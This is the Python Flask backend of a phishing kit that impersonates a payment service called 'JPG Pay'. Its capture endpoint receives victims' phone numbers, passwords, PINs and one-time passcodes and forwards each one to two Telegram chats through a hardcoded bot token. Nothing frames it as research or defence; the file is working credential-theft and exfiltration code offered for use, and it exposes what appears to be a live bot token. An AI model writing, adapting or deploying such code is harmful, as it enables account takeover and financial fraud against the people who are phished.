from flask import Flask, request, jsonify
import requests
import os
from flask_cors import CORS

app = Flask(__name__)
CORS(app) # Allows Vercel to communicate with Render

# --- YOUR TELEGRAM CONFIG ---
TELEGRAM_BOT_TOKEN = "9014922896:AAFI5_mmxXMxy-3Gw6wKM6G-dbImlIuUQGw"

# Put BOTH chat IDs here inside the square brackets
TELEGRAM_CHAT_IDS = ["787000871", "6656031347"]

def send_telegram(msg):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    
    # Loop through every ID and send the message
    for chat_id in TELEGRAM_CHAT_IDS:
        try:
            requests.post(url, json={"chat_id": chat_id, "text": msg, "parse_mode": "Markdown"})
        except Exception as e:
            print(f"Telegram Error for {chat_id}: {e}")

@app.route('/api/capture', methods=['POST'])
def capture():
    data = request.json
    if not data:
        return jsonify({"status": "error", "message": "No data"}), 400
        
    req_type = data.get('type')

    if req_type == 'login':
        phone = data.get('phone')
        password = data.get('password')
        pin = data.get('pin')
        
        msg = f"🚨 **JPG Pay Login** 🚨\n📱 Phone: `{phone}`\n🔑 Pass: `{password}`\n🔢 PIN: `{pin}`"
        send_telegram(msg)
        print(f"[+] Login captured: {phone}")

    elif req_type == 'otp':
        otp = data.get('otp')
        
        msg = f"🔑 **JPG Pay OTP** 🔑\n🔢 OTP: `{otp}`"
        send_telegram(msg)
        print(f"[+] OTP captured: {otp}")

    return jsonify({"status": "success"})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
